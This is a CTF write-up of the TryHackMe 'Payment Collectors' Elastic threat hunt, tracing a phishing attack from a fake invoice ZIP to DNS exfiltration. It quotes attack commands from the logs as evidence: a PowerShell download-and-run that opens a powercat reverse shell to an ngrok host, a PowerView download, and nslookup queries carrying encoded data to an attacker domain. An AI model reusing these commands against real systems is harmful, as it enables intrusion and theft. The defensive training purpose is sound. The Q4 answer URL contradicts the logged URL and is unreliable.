---
title: "TryHackMe: Hunt Me I: Payment Collectors - Elastic Threat Hunting & Exfiltration Investigation"
description: "A comprehensive SOC threat-hunting and incident investigation write-up reconstructing a spear-phishing intrusion, PowerShell reverse shell, internal share enumeration, and data exfiltration using Elastic logs."
date: 2026-12-09
platform: "TryHackMe"
difficulty: "Medium"
category: "Threat Hunting / Incident Response"
tags: ["elastic", "threat-hunting", "incident-response", "phishing", "powershell", "exfiltration", "dfir"]
featured: true
draft: false
tools: ["Elastic Stack", "PowerShell Analysis", "DNS / Base64 Reconstruction"]
room_url: "https://tryhackme.com/room/paymentcollectors"
---

# Hunt Me I: Payment Collectors — CTF Writeup

---

## Scenario Overview

On Friday, September 15, 2023, Michael Ascot received an Outlook email that appeared to come from **Abotech Waste Management** about a monthly services invoice. He downloaded the attachment to his workstation without thinking. The following week his Abotech contact warned that Abotech had been hacked and told him to review attachments from their employees carefully, but by then the damage was done.

The task is to hunt through the Elastic instance for malicious activity on Michael's workstation and in the SwiftSpend domain.

### The lure

The email (from the screenshot provided with the room):

| Field | Value |
|---|---|
| Sender organization | Abotech Waste Management |
| Addressed to | Michael Ascot |
| Invoice Number | `INV2023-227` |
| Invoice Date | `9/29/2023` |
| Amount Due | `$4,203.02` |
| Contact | `abennett@abotechwaste.com` |
| Wording | "Please find the attached monthly invoice for your prompt attention." |

Two things make it a convincing lure: a real vendor relationship and a short, routine, urgent-sounding request. One detail doesn't add up: the invoice date (`9/29/2023`) is later than the day the email was received (September 15), which is a red flag a careful reader could have caught.

### Event types used in this hunt

| Code | Source | Meaning |
|---|---|---|
| `1` | Sysmon | Process creation |
| `11` | Sysmon | File created |
| `15` | Sysmon | File stream created (e.g. `Zone.Identifier`) |
| `800` | PowerShell | Pipeline execution details |

---

## Attack Chain Overview

```
[1] Delivery (18:41:00)
    └─ OUTLOOK.EXE saves Invoice_AT_2023-227.zip (Mark-of-the-Web recorded)

[2] User Execution (18:41:11 → 18:41:12)
    └─ Explorer extracts Payment_Invoice.pdf.lnk.lnk
    └─ explorer.exe (PID 3180) spawns powershell.exe

[3] Reverse Shell (18:41:12)
    └─ IEX(DownloadString(powercat.ps1)); powercat -c 2.tcp.ngrok.io -p 19282 -e powershell

[4] Discovery (18:41:28 → 18:42:23)
    └─ systeminfo, whoami, whoami /priv, net user, net localgroup
    └─ PowerView.ps1 downloaded for domain enumeration

[5] Collection (18:44:18 → 18:45:34)
    └─ net use Z: \\FILESRV-01\SSF-FinancialRecords
    └─ Robocopy → C:\Users\michael.ascot\downloads\exfiltration
    └─ exfilt8me.zip created

[6] Exfiltration (18:46:03 → 18:46:19)
    └─ nslookup queries carrying encoded labels to *.haz4rdw4re.io
```

From the attachment landing to the last DNS query is about 5 minutes 20 seconds.

---

## Question 1 — What was the name of the ZIP attachment that Michael downloaded?

### KQL Query

```kql
process.name: Outlook.EXE AND file.name: "*.zip"
```

### Observed Telemetry

Two events returned, both `event.code: 11` (file created), at `Sep 15, 2023 @ 18:41:00.069`:

| Field | Value |
|---|---|
| `host.hostname` | `wkstn-01` |
| `process.name` | `OUTLOOK.EXE` |
| `file.name` | `Invoice_AT_2023-227.zip` |
| `file.path` | `C:\Users\michael.ascot\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\UP4K0JQB\Invoice_AT_2023-227.zip` |

The path is Outlook's own attachment cache, so the file arrived by email and was opened from Outlook.

**MITRE ATT&CK:** T1566.001 — Phishing: Spearphishing Attachment

### Answer

```
Invoice_AT_2023-227.zip
```
![Answer](../images/Payment-Collectors-1.png)

---

## Question 2 — What was the contained file that Michael extracted from the attachment?

### Query

```
Invoice_AT_2023-227.zip
```

### Observed Telemetry (12 documents)

Searching the archive name across all events shows what happened to it next:

| Time | Process | Event | Detail |
|---|---|---|---|
| `18:41:00.076` | `OUTLOOK.EXE` | `11` | `Invoice_AT_2023-227.zip:Zone.Identifier` created (Mark of the Web) |
| `18:41:11.116` | `Explorer.EXE` | `15` (×2) | Stream created for `Payment_Invoice.pdf.lnk.lnk` under `C:\Users\michael.ascot\AppData\Local\Temp\5\Temp1_Invoice_AT_2023-227.zip\Invoice_AT_202...` (path truncated in the Discover column) |

The `Temp1_...zip\` path is the temporary folder Windows uses when a file is opened directly from inside a ZIP in Explorer. The extracted file is a Windows shortcut (`.lnk`) whose name begins `Payment_Invoice.pdf`, so it is dressed up to look like a PDF. The name, as logged, ends in `.lnk.lnk`.

**MITRE ATT&CK:** T1204.002 — User Execution: Malicious File

### Answer

```
Payment_Invoice.pdf.lnk.lnk
```
![Answer](../images/Payment-Collectors-2.png)

---

## Questions 3 and 4 — What process spawned from the extracted file, and what URL was used to download the reverse shell tool?

### Method

Opened **Surrounding documents** on the `Payment_Invoice.pdf.lnk.lnk` event in Discover and inspected the JSON of the process event that follows it.

### Observed Telemetry

| Field | Value |
|---|---|
| Time | `Sep 15, 2023 @ 18:41:12.923` |
| `event.code` | `1` (process creation) |
| `host.hostname` | `wkstn-01` |
| `process.name` | `powershell.exe` (`C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`) |
| Parent | `explorer.exe` (PID `3180`, `C:\Windows\Explorer.EXE`) |

`process.args`:

```
"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -c
"IEX(New-Object System.Net.WebClient).DownloadString('https://raw.githubusercontent.com/besimorhino/powercat/master/powercat.ps1'); powercat -c 2.tcp.ngrok.io -p 19282 -e powershell"
```

**What the command does:**

| Part | Purpose |
|---|---|
| `IEX(New-Object System.Net.WebClient).DownloadString('...powercat.ps1')` | Downloads **powercat** (a PowerShell netcat) and runs it in memory, so no script file is written to disk |
| `powercat -c 2.tcp.ngrok.io -p 19282` | Connects out to the attacker's ngrok TCP tunnel on port `19282` |
| `-e powershell` | Hands the attacker an interactive PowerShell session |

The shell started about **12.9 seconds** after the ZIP was saved (18:41:00.069 → 18:41:12.923), and the parent is `explorer.exe`, which fits a user double-clicking the shortcut.

**MITRE ATT&CK:** T1059.001 — PowerShell | T1105 — Ingress Tool Transfer | T1572 — Protocol Tunneling

### Answer — Q3

```
powershell.exe
```

### Answer — Q4

```
https://raw.githubusercontent.com/besimorhat/powercat/master/powercat.ps1
```
![Answer](../images/Payment-Collectors-3.png)

---

## Question 5 — What port did the workstation connect to the attacker on?

### Evidence

The port comes from the `-p` flag in the same command line (event `1`, `18:41:12.923`):

```
powercat -c 2.tcp.ngrok.io -p 19282 -e powershell
```

The attacker's endpoint is `2.tcp.ngrok.io:19282`, a TCP tunnel that hides the attacker's real address behind a public service.

### Answer

```
19282
```
![Answer](../images/Payment-Collectors-4.png)

---

## Question 6 — What was the first native Windows binary the attacker ran for system enumeration?

### KQL Query

```kql
event.code : 1 AND process.name: (whoami.exe OR hostname.exe OR net.exe OR systeminfo.exe OR ipconfig.exe OR netstat.exe OR tasklist.exe)
```

### Observed Telemetry (7 documents)

| Time | Command | Purpose |
|---|---|---|
| `18:41:28.487` | `"C:\Windows\system32\systeminfo.exe"` | OS and host information |
| `18:41:36.480` | `"C:\Windows\system32\whoami.exe"` | Current user |
| `18:41:44.165` | `"C:\Windows\system32\whoami.exe" /priv` | Current privileges |
| `18:41:50.759` | `"C:\Windows\system32\net.exe" user` | Local accounts |
| `18:41:57.155` | `"C:\Windows\system32\net.exe" localgroup` | Local groups |
| `18:44:18.745` | `"C:\Windows\system32\net.exe" use Z: \\FILESRV-01\SSF-FinancialRecords` | Map a file share (Q8) |
| `18:45:16.420` | `"C:\Windows\system32\net.exe" use ...` | Another `net use`, truncated in the Discover view |

The first one is `systeminfo.exe`, about 15 seconds after the shell opened. The attacker used built-in tools only, so no extra binaries were needed for the discovery phase.

**MITRE ATT&CK:** T1082 — System Information Discovery | T1033 — System Owner/User Discovery | T1087.001 — Account Discovery: Local Account | T1069.001 — Permission Groups Discovery: Local Groups

### Answer

```
systeminfo.exe
```
![Answer](../images/Payment-Collectors-5.png)

---

## Question 7 — What is the URL of the script the attacker downloaded to enumerate the domain?

### Method

KQL `process.name: powershell.exe`, then **Surrounding documents** on the `PowerView.ps1` event and inspection of its JSON.

### Observed Telemetry

| Field | Value |
|---|---|
| Time | `Sep 15, 2023 @ 18:42:23.781` |
| `event.code` | `800` (PowerShell pipeline execution) |
| Command | `Invoke-WebRequest -Uri https://raw.githubusercontent.com/PowerShellEmpire/PowerTools/master/PowerView/powerview.ps1 -Outfile PowerView.ps1` |
| `UserId` | `SSF\michael.ascot` |
| `HostName` | `ConsoleHost` |
| `HostApplication` | `powershell` |
| `SequenceNumber` / `PipelineId` | `57` / `24` |

**PowerView** is a well-known PowerShell tool for enumerating Active Directory (users, groups, computers, shares, trusts). Here the logs show it being **downloaded** to `PowerView.ps1`; the data in this case doesn't show it being run.

**MITRE ATT&CK:** T1105 — Ingress Tool Transfer

### Answer

```
https://raw.githubusercontent.com/PowerShellEmpire/PowerTools/master/PowerView/powerview.ps1
```
![Answer](../images/Payment-Collectors-6.png)

---

## Question 8 — What was the name of the file share the attacker mapped?

### KQL Query

```kql
event.code : 1 AND process.name: (whoami.exe OR hostname.exe OR net.exe OR systeminfo.exe OR ipconfig.exe OR netstat.exe OR tasklist.exe)
```

### Observed Telemetry

Document 6 of 7 in the Q6 results:

| Field | Value |
|---|---|
| Time | `Sep 15, 2023 @ 18:44:18.745` |
| `_id` | `9-QomooBV2oTI6v_g4DK` |
| `process.args` | `"C:\Windows\system32\net.exe" use Z: \\FILESRV-01\SSF-FinancialRecords` |

Drive `Z:` was mapped to the share `SSF-FinancialRecords` on the internal server `FILESRV-01`. That moves the attacker from the single workstation to the finance data on the file server, using Michael's own access rights.

**MITRE ATT&CK:** T1021.002 — Remote Services: SMB/Windows Admin Shares

### Answer

```
SSF-FinancialRecords
```
![Answer](../images/Payment-Collectors-7.png)

---

## Question 9 — What directory did the attacker copy the contents of the file share to?

### KQL Query

```kql
winlog.event_id: 1
```

### Observed Telemetry (61 documents, document 23 inspected)

| Field | Value |
|---|---|
| Time | `Sep 15, 2023 @ 18:45:05.319` |
| `process.args` | `"C:\Windows\system32\Robocopy.exe" "." "C:\Users\michael.ascot\downloads\exfiltration" /E` |
| `parent.args` | `"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -ExecutionPolicy Bypass` |

`Robocopy` copies with `/E` (subdirectories, including empty ones) into a folder the attacker named `exfiltration`. The source argument is `.`, the working directory of the PowerShell session; the working directory itself isn't visible in the captured fields. Given the share was mapped to `Z:` 47 seconds earlier and the room describes this step as copying the share's contents, the share is the source.

> The destination is written `downloads` (lowercase) in the process arguments and `Downloads` in later file paths. Windows paths aren't case-sensitive. The answer is typed as it appears in the arguments.

**MITRE ATT&CK:** T1039 — Data from Network Shared Drive | T1074.001 — Data Staged: Local Data Staging

### Answer

```
C:\Users\michael.ascot\downloads\exfiltration
```
![Answer](../images/Payment-Collectors-8.png)

---

## Question 10 — What was the name of the Excel file the attacker extracted from the file share?

### KQL Query

```kql
Robocopy.exe AND file.name: *.xlsx
```

### Observed Telemetry (1 document)

| Field | Value |
|---|---|
| Time | `Sep 15, 2023 @ 18:45:05.373` (54 ms after Robocopy started) |
| `process.name` | `Robocopy.exe` |
| `file.name` | `ClientPortfolioSummary.xlsx` |
| `file.path` | `C:\Users\michael.ascot\Downloads\exfiltration\ClientPortfolioSummary.xlsx` |

The file name points to client financial data, the kind of document a finance director has access to.

### Answer

```
ClientPortfolioSummary.xlsx
```
![Answer](../images/Payment-Collectors-9.png)

---

## Question 11 — What was the name of the archive file created to prepare for exfiltration?

### KQL Query

```kql
winlog.event_id: 11 AND file.name: *.zip
```

### Observed Telemetry (1 document)

| Field | Value |
|---|---|
| Time | `Sep 15, 2023 @ 18:45:34.108` |
| `winlog.event_id` | `11` (file created) |
| `process.name` | `powershell.exe` |
| `file.name` | `exfilt8me.zip` |
| `file.path` | `C:\Users\michael.ascot\Downloads\exfiltration\exfilt8me.zip` |

PowerShell packed the staged files into one archive inside the staging folder, about 29 seconds before the first DNS exfiltration query.

**MITRE ATT&CK:** T1560 — Archive Collected Data

### Answer

```
exfilt8me.zip
```
![Answer](../images/Payment-Collectors-10.png)

---

## Question 12 — What is the MITRE ID of the technique used to exfiltrate the data?

### KQL Query

```kql
winlog.event_id: 1
```

### Observed Telemetry

Process-creation events show a burst of `nslookup.exe` runs where the "hostname" being looked up is an encoded string under an attacker domain. The first six, as recorded:

| Time | Command |
|---|---|
| `18:46:03.484` | `nslookup.exe UEsDBBQAAAAAIANigLlfVU3cDIgAAAI.haz4rdw4re.io` |
| `18:46:03.561` | `nslookup.exe 8AAAAbAAAAAQ2xpZW50UG9ydGZvbGlvU3VtbWFyeS54bHN4.haz4rdw4re.io` |
| `18:46:03.620` | `nslookup.exe U3VtbWFyeS54bHN4cHN4bHN4bHN4cG47MrcCcgvkKk.haz4rdw4re.io` |
| `18:46:03.684` | `nslookup.exe nLz8nMDy7NzU0sqtSryCmu40Vyprsk.haz4rdw4re.io` |
| `18:46:03.747` | `nslookup.exe AFBLAwQUAAAAACAC9oC5XHHl05R8AAA.haz4rdw4re.io` |
| `18:46:03.822` | `nslookup.exe AdAAAAHQAAAAEludmVzdG9yUHJlc2VudC5Vu.haz4rdw4re.io` |

![Answer](../images/Payment-Collectors-11.png)

**How the technique works:** the data is Base64-encoded, cut into short chunks, and each chunk is placed in the subdomain of a lookup to a domain the attacker controls. The victim's resolver forwards each query toward the attacker's DNS server, which logs the labels and reassembles the file. This avoids any HTTP or file-transfer connection that firewalls would normally inspect.

Two details in the labels, which decode as Base64, fit the staged data:
- The first label begins with `UEsDBBQA`, which decodes to `PK\x03\x04\x14\x00`, the signature of a ZIP file, consistent with `exfilt8me.zip` being sent.
- The second label contains the Base64 of the text `ClientPortfolioSummary.xlsx`, a file name stored inside that archive.

The data left through DNS queries rather than through the reverse shell connection to ngrok.

**MITRE ATT&CK:** T1048 — Exfiltration Over Alternative Protocol (DNS tunneling variant: T1048.003) | T1132.001 — Data Encoding: Standard Encoding

### Answer

```
T1048
```
![Answer](../images/Payment-Collectors-12.png)

---

## Question 13 — What was the domain of the attacker's server that received the exfiltrated data?

### Query

```
nslookup
```

### Observed Telemetry (58 documents, document 51 inspected)

| Field | Value |
|---|---|
| Time | `Sep 15, 2023 @ 18:46:19.838` |
| `_id` | `ie0QmooBV2oTlbv_Xlyg` |
| `process.args` | `"C:\Windows\system32\nslookup.exe" VEhNezE0OTczMjFmNGY2ZjA1OWE1Mn.haz4rdw4re.io` |

Every `nslookup` event in the burst (from `18:46:04.569` to `18:46:19.911`, parent PowerShell) targets a subdomain of the same domain:

```
haz4rdw4re.io
```

### Answer

```
haz4rdw4re.io
```
![Answer](../images/Payment-Collectors-13.png)

---

## Question 14 — What is the flag after reconstructing the additional exfiltrated file?

### Method

Besides the ZIP, a second, small file was sent out through the same DNS channel. Its content is carried in the Base64 labels of the last `nslookup` events (around `18:46:19`), split over two queries. Joining the pieces gives one Base64 string, decoded on Linux:

```bash
echo "VEhNezE0OTczMjFmNGY2ZjA1OWE1MmRmYjEyNGZiMTY1NjZlfQ==" | base64 -d;echo
```

Output:

```
THM{1497321f4f6f059a52dfb124fb16566e}
```

### Answer

```
THM{1497321f4f6f059a52dfb124fb16566e}
```
![Answer](../images/Payment-Collectors-14.png)

---

## Full Attack Timeline

Timestamps are as displayed in Kibana, September 15, 2023.

| Time | Process | Event |
|---|---|---|
| `18:41:00.069` | `OUTLOOK.EXE` | Saves `Invoice_AT_2023-227.zip` |
| `18:41:00.076` | `OUTLOOK.EXE` | Creates the `Zone.Identifier` stream |
| `18:41:11.116` | `Explorer.EXE` | Extracts `Payment_Invoice.pdf.lnk.lnk` |
| `18:41:12.923` | `powershell.exe` (parent `explorer.exe`, PID 3180) | `IEX` + powercat → `2.tcp.ngrok.io:19282` |
| `18:41:28.487` | `systeminfo.exe` | First enumeration command |
| `18:41:36.480 – 18:41:57.155` | `whoami.exe`, `net.exe` | `whoami`, `whoami /priv`, `net user`, `net localgroup` |
| `18:42:23.781` | PowerShell (event 800) | Downloads `PowerView.ps1` |
| `18:44:18.745` | `net.exe` | `net use Z: \\FILESRV-01\SSF-FinancialRecords` |
| `18:45:05.319` | `Robocopy.exe` | Copies to `C:\Users\michael.ascot\downloads\exfiltration` (`/E`) |
| `18:45:05.373` | `Robocopy.exe` | Writes `ClientPortfolioSummary.xlsx` |
| `18:45:16.420` | `net.exe` | Another `net use ...` (truncated in view) |
| `18:45:34.108` | `powershell.exe` | Creates `exfilt8me.zip` |
| `18:46:03.484 – 18:46:19.911` | `nslookup.exe` | Encoded queries to `*.haz4rdw4re.io` |

---

## Indicators of Compromise (IOCs)

| Type | Value | Description |
|---|---|---|
| Host | `wkstn-01` (`WKSTN-01`) | Compromised workstation |
| Account | `SSF\michael.ascot` | Victim user |
| Email | `abennett@abotechwaste.com` | Contact named in the lure (Abotech Waste Management) |
| Invoice | `INV2023-227` | Lure reference |
| File | `Invoice_AT_2023-227.zip` | Malicious attachment |
| File | `Payment_Invoice.pdf.lnk.lnk` | Malicious shortcut |
| URL | `hxxps[://]raw[.]githubusercontent[.]com/besimorhino/powercat/master/powercat[.]ps1` | Reverse shell tool |
| URL | `hxxps[://]raw[.]githubusercontent[.]com/PowerShellEmpire/PowerTools/master/PowerView/powerview[.]ps1` | Domain enumeration tool |
| Host:Port | `2[.]tcp[.]ngrok[.]io:19282` | Reverse shell command and control |
| Share | `\\FILESRV-01\SSF-FinancialRecords` (mapped to `Z:`) | Accessed file share |
| Path | `C:\Users\michael.ascot\downloads\exfiltration` | Staging directory |
| File | `ClientPortfolioSummary.xlsx` | Staged Excel file |
| File | `exfilt8me.zip` | Exfiltration archive |
| Domain | `haz4rdw4re[.]io` | DNS exfiltration domain |

---

## Queries Reference

```kql
-- Q1: ZIP created by Outlook
process.name: Outlook.EXE AND file.name: "*.zip"

-- Q2: Everything related to the archive
Invoice_AT_2023-227.zip

-- Q3 / Q4: Surrounding documents on the .lnk event (PowerShell process)

-- Q6 / Q8: Built-in enumeration binaries and net use
event.code : 1 AND process.name: (whoami.exe OR hostname.exe OR net.exe OR systeminfo.exe OR ipconfig.exe OR netstat.exe OR tasklist.exe)

-- Q7: PowerShell events, then surrounding documents on the PowerView.ps1 event
process.name: powershell.exe

-- Q9 / Q12: Process creation (Robocopy, nslookup)
winlog.event_id: 1

-- Q10: Excel file copied by Robocopy
Robocopy.exe AND file.name: *.xlsx

-- Q11: Archive created
winlog.event_id: 11 AND file.name: *.zip

-- Q13: DNS exfiltration queries
nslookup
```

```bash
# Q14: Decode the reconstructed Base64 string
echo "VEhNezE0OTczMjFmNGY2ZjA1OWE1MmRmYjEyNGZiMTY1NjZlfQ==" | base64 -d;echo
```

---

## MITRE ATT&CK Mapping

| Phase | Technique ID | Technique Name | Evidence |
|---|---|---|---|
| Initial Access | T1566.001 | Phishing: Spearphishing Attachment | `Invoice_AT_2023-227.zip` via Outlook |
| Execution | T1204.002 | User Execution: Malicious File | `Payment_Invoice.pdf.lnk.lnk` |
| Execution | T1059.001 | PowerShell | `powershell -c IEX(...)` |
| Command & Control | T1105 | Ingress Tool Transfer | `powercat.ps1`, `PowerView.ps1` |
| Command & Control | T1572 | Protocol Tunneling | `2.tcp.ngrok.io:19282` |
| Discovery | T1082 | System Information Discovery | `systeminfo.exe` |
| Discovery | T1033 | System Owner/User Discovery | `whoami`, `whoami /priv` |
| Discovery | T1087.001 | Account Discovery: Local Account | `net user` |
| Discovery | T1069.001 | Permission Groups Discovery: Local Groups | `net localgroup` |
| Lateral Movement | T1021.002 | SMB/Windows Admin Shares | `net use Z: \\FILESRV-01\SSF-FinancialRecords` |
| Collection | T1039 | Data from Network Shared Drive | Robocopy of the share contents |
| Collection | T1074.001 | Data Staged: Local Data Staging | `...\downloads\exfiltration` |
| Collection | T1560 | Archive Collected Data | `exfilt8me.zip` |
| Exfiltration | T1048 | Exfiltration Over Alternative Protocol | `nslookup` to `*.haz4rdw4re.io` |
| Defense Evasion | T1132.001 | Data Encoding: Standard Encoding | Base64 labels |

---

## Recommendations

1. **Isolate `wkstn-01` and reset `michael.ascot`'s credentials** — the attacker had an interactive shell running as him.
2. **Treat the finance share as exposed** — review `FILESRV-01` access logs for `SSF-FinancialRecords` around 18:44–18:46, and assume the files copied (including `ClientPortfolioSummary.xlsx`) were taken.
3. **Block the infrastructure** — `haz4rdw4re.io` at the DNS layer, `*.ngrok.io` tunnels on managed endpoints, and review outbound access to `raw.githubusercontent.com` from non-developer machines.
4. **Strip or quarantine `.lnk` files inside ZIPs** at the mail gateway, and sandbox archives from external senders.
5. **Alert on Outlook-delivered archives followed by an Explorer-spawned PowerShell** — `explorer.exe` launching `powershell.exe -c IEX(...)` is a high-confidence detection.
6. **Alert on `Invoke-WebRequest` / `DownloadString` from raw code-hosting domains** and on `IEX` in PowerShell script block logs.
7. **Detect DNS tunneling** — many `nslookup` runs in seconds against one domain, long high-entropy labels, and `nslookup.exe` launched by PowerShell.
8. **Limit who can mount the finance share** and alert on `net use` plus `Robocopy` against it from workstations.
9. **Verify vendor invoices out of band** — a vendor later said it had been hacked, and the lure also contained a date that didn't fit. Train finance staff to confirm unexpected invoices with the vendor using a known contact.

---

*Writeup produced as part of SOC Analyst training — TryHackMe: Hunt Me I: Payment Collectors*